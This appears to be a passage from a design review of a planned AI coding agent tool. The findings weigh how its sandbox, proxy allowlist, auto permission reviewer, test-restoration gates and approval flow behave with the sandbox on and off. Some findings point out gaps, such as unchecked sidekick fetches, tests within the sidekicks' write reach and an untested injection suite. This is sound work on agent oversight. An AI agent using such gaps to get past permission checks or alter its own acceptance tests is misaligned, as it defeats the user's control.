**Problem:** The reviewer moved to M1, but its dependencies stayed in M2. It reads 'human-typed messages and the signed-off plan from the journal', while M1 has only an 'append-only merge and landing journal', and plan sign-off and the run record are M2. Auto denials lead to Parked, but the only exit is 'Parked | The user answers from the review queue', and the review queue is M2. It is charged to a run budget that also arrives in M2. M1's done-when does not test the reviewer at all, so a parked M1 task has no way out.

**Fix proposed:** Add to M1: journal entries for human messages and the current plan, attended auto falling back to a TUI prompt at the denial limit with no Parked state, reviewer spend charged to the session ceiling, and a done-when that the reviewer fails closed and waits when unavailable.

**Second reviewer:** Narrowed. The Parked exit holds: 'The user answers from the review queue', and the review queue is M2, while auto denials 'park the task' in M1. The M1 done-when never names the reviewer. Two corrections: the session store has held 'task states and plan versions' since M0, so the journal input is mostly a naming and sign-off gap; and 'The user cancels or abandons' exists, so a parked task can be ended but not resumed, rather than having 'no way out'.

## F16: major, DOWNGRADED

**Text:** Any session with a run record, including /goal, a daemon run or -p, is unattended

**Problem:** The run record is M2, but -p is needed earlier: M0's headless lead and done-when ('Lead-only Fusor completes the sample set end to end, with costs logged.') and M1's published sample test. Before M2, -p has no definition as attended or unattended, and 'the rules for unattended runs' also arrive in M2. If -p denies as written, with no sandbox and no allow set, the sample tasks cannot run commands. Neither milestone defines an eval permission setup, and results depend on which one is used.

**Fix proposed:** Define -p from M0 as unattended without a run record, add a user-level eval permission profile to the M0 eval harness (same profile for lead-only and pairing arms), and record the sandbox and permission settings with the published results.

**Second reviewer:** Major to minor. The sequencing gap is real: 'Any session with a run record ... or -p' depends on an M2 record, and 'the rules for unattended runs' arrive in M2. But nothing blocks the sample test: Fusor keeps the 'same modes' and 'Same slash commands and flags', and user-level allow rules exist from M0, so an eval setup is available. What remains is an unstated setup that should be recorded with results.

**Problem with the fix:** None. It adds no gate and keeps the small sample test.

## F17: major, DOWNGRADED

**Text:** Delegation works with the sandbox on and off. Sandbox and injection suites pass.

**Problem:** The default mode has no passing criterion. A sandbox suite says nothing about the off path, and 'injection suite' has no stated mode, so it could pass only with the sandbox on while the shipped default goes untested, or be unpassable with it off. 'Works' sets no measure of prompt load, so M1 could pass while the F01 flood remains. M2's 'A fake-model multi-day run finishes by itself through a kill in every state' also names no mode.

**Fix proposed:** Run the injection suite in the default off configuration with stated expected outcomes per attack (blocked by tool layer, or a listed known escape), and require M1 and M2 done-whens to pass with the sandbox off, attended and auto, on a repo with no prior allow rules.

**Second reviewer:** Major to minor. 'The default mode has no passing criterion' is false: 'Delegation works with the sandbox on and off' names the off path, and 'session logs track the approval rate' gives prompt load a measure, though no threshold. What remains: the injection suite's mode and expected outcomes are unstated, as is the mode of M2's 'fake-model multi-day run'.

**Problem with the fix:** No settled decision broken: these are release tests, not a savings gate. Do not add a numeric prompt-load gate without an owner decision.

## F18: minor, CONFIRMED

**Text:** their fetches go through the proxy allowlist

**Problem:** Leftover. The proxy is 'network proxy for the sandbox', so with the sandbox off a sidekick's WebFetch has no defined check, and this line reads as though the proxy must run in every mode.

**Fix proposed:** Write 'with the sandbox on, through the proxy allowlist; with it off, under the same per-domain permission and secret-scanned URLs as the lead'.

**Second reviewer:** 'their fetches go through the proxy allowlist' is unconditional, but the proxy exists only 'With the sandbox on' (Network row) and M1 lists 'network proxy for the sandbox'. With it off, a sidekick fetch has no defined check; the 'per-domain permission and secret-scanned URLs' text covers 'the lead' only.

## F19: minor, CONFIRMED

**Text:** tests outside sidekicks' write reach

**Problem:** Leftover. Nothing puts tests out of reach in any mode; the actual control is restoration at gate time from the sign-off commit. Built literally, this implies a path fence that does not exist with the sandbox off, and the mechanism depends on the pinned SHA being trustworthy.

**Fix proposed:** Replace with 'acceptance files restored by the harness at every gate from a sign-off commit pinned in the journal'.

**Second reviewer:** 'tests outside sidekicks' write reach' has no mechanism in any mode, since sandbox writes go to 'the task directory', which holds the tests. The real control is 'restored from the sign-off commit unless the item authorises changing them'.

**Problem with the fix:** The replacement wording must keep the 'unless the item authorises changing them' exception, or it changes the rule.

## F20: minor, CONFIRMED

**Text:** The run record captures the allowlisted environment and toolchain paths

**Problem:** Leftover. The environment is allowlisted only with the sandbox on, so with it off the resume check has nothing defined to capture or compare, and a daemon started by launchd or systemd has a different environment from the user's shell.

**Fix proposed:** Capture the filtered child environment in both modes, and define which changes block resume.

**Second reviewer:** 'The run record captures the allowlisted environment' depends on 'With the sandbox on, the environment is allowlisted'. With the default off, only 'secret-named variables' are removed, so no allowlist exists to capture or compare on resume.

**Problem with the fix:** Capturing the filtered environment persists values of variables that are not secret-named but may still hold secrets. Store names and hashes, or scan first, in line with 'A scanner checks every ... persisted artifact'.

## F21: minor, CONFIRMED

**Text:** /sandbox or a setting turns it on

**Problem:** Toggling on a live session is undefined. Live sidekicks and gates have no stated behaviour, turning it off mid-run is a widening not listed under the pinned profile, and 'Fusor stops' has no mapping onto a run state when the sandbox fails to start on resume of a long run. A daemon run also has no status line, so 'always shows' does not reach it.

**Fix proposed:** Pin sandbox state per run and apply toggles at the next task start, treat turning it off as a widening that needs acknowledgement, map a start failure to run state Paused, and show sandbox state in fusor runs.

**Second reviewer:** '/sandbox or a setting turns it on' has no live-toggle rule, and 'Fusor stops' has no run-state mapping. Partial answer only: 'The permission profile is pinned at run start ... widening waits for acknowledgement' could cover turning it off in a run, but the sandbox is not named there. 'the status line always shows' does not reach fusor runs.

**Problem with the fix:** Do not add a second acknowledgement in attended sessions: the user's own /sandbox off is the acknowledgement, and extra friction runs against the owner's goal. Keep the acknowledgement for pinned runs.

## F22: minor, CONFIRMED

**Text:** a Claude Code auto setting falls back to prompts until the reviewer ships

**Problem:** The reviewer now ships in M1, and this wording implies that a Claude Code auto setting activates it from then on, which contradicts 'auto needs a Fusor flag or setting' and 'The user opts in with a Fusor flag or setting.' With the sandbox off, the reviewer is the main check, so activating it from an inherited setting changes what runs without an opt-in.

**Fix proposed:** Change to 'a Claude Code auto setting always falls back to prompts, and is reported'.

**Second reviewer:** 'a Claude Code auto setting falls back to prompts until the reviewer ships' contradicts 'auto needs a Fusor flag or setting' in the same cell, once M1 lists 'permission policy and auto reviewer'. Read literally, an inherited setting would activate the reviewer from M1 with no Fusor opt-in.

## F23: minor, REFUTED

**Text:** The lasting option appears only when the prompt can show everything it would allow.

**Problem:** This rule came from widening by one named host or path. With the sandbox off, read literally, it removes the lasting option for npm test, make and cargo test, since those run repo code the prompt cannot show. Those are the commands where a lasting rule is most needed, so it worsens F01.

**Fix proposed:** Define 'everything it would allow' as every command string the rule pattern matches, and have the prompt add a line saying such commands run repo code.

**Second reviewer:** The doc itself treats saved rules on test runs as normal: 'An attended test run can execute a clean-looking landed change with the user's rights, with no prompt if a saved rule matches'. So 'everything it would allow' means what the named rule matches, not what the repo code does. The choice is worded 'don't ask again for a named rule', and the only stated exclusion is 'A bare shell can never become a rule'.

## F24: minor, DOWNGRADED

**Text:** Every approval has a way to settle: it is denied, the task parks, and other plan items carry on.

**Problem:** With the sandbox off, an unattended lead's own commands now escalate too, but lead exploration and lead-owned steps have no task or attempt to park ('Unattended, lead-owned steps enter at Takeover gates'), and the one-shot grant is defined per 'task attempt'. The lead-side path is undefined, and that could stall the whole run in Needs you.

**Fix proposed:** Add a parked state to lead-owned steps keyed on the plan item, with grants scoped to item and action, and tell the lead to carry on with other items.

**Second reviewer:** Stays minor, and narrower. The stall claim fails: 'Denials: the sidekick or lead gets a structured result with any comment, and carries on. If nobody can answer, the request is denied'. Also 'Unattended, the lead works in its own task directory'. What remains: 'Otherwise ... Unattended, the task parks' and the grant 'for that action and task attempt' do not say whether a lead-owned step parks or is denied, or how a queued Yes applies to it.

**Problem with the fix:** None. Denying with a structured result is an acceptable simpler alternative to adding a new parked state.

## F25: minor, CONFIRMED

**Text:** Any acceptance command, URL or new dependency that did not come from the user's request or the repo's standard gates needs user approval.

**Problem:** With network unrestricted, a URL or dependency inside an allowed command is invisible to the policy, so this holds only for parsed commands and tool calls; lockfile comparison catches new dependencies only after the fact. It also conflicts with 'In auto, the reviewer decides', leaving undefined who settles these in auto.

**Fix proposed:** Scope the rule to parsed commands and tool calls, say new dependencies are also caught at lockfile comparison, and state whether the reviewer may settle these in auto or they park.

**Second reviewer:** Narrowed. 'Any acceptance command, URL or new dependency ... needs user approval' cannot see a URL or dependency inside an allowed command with 'Network | Unrestricted by default'. The auto conflict is partly answered: 'a separate reviewer stands in for the user' and the 'Commands outside policy' owner row. So the remaining ambiguity is only whether that stand-in extends to acceptance commands and new dependencies.
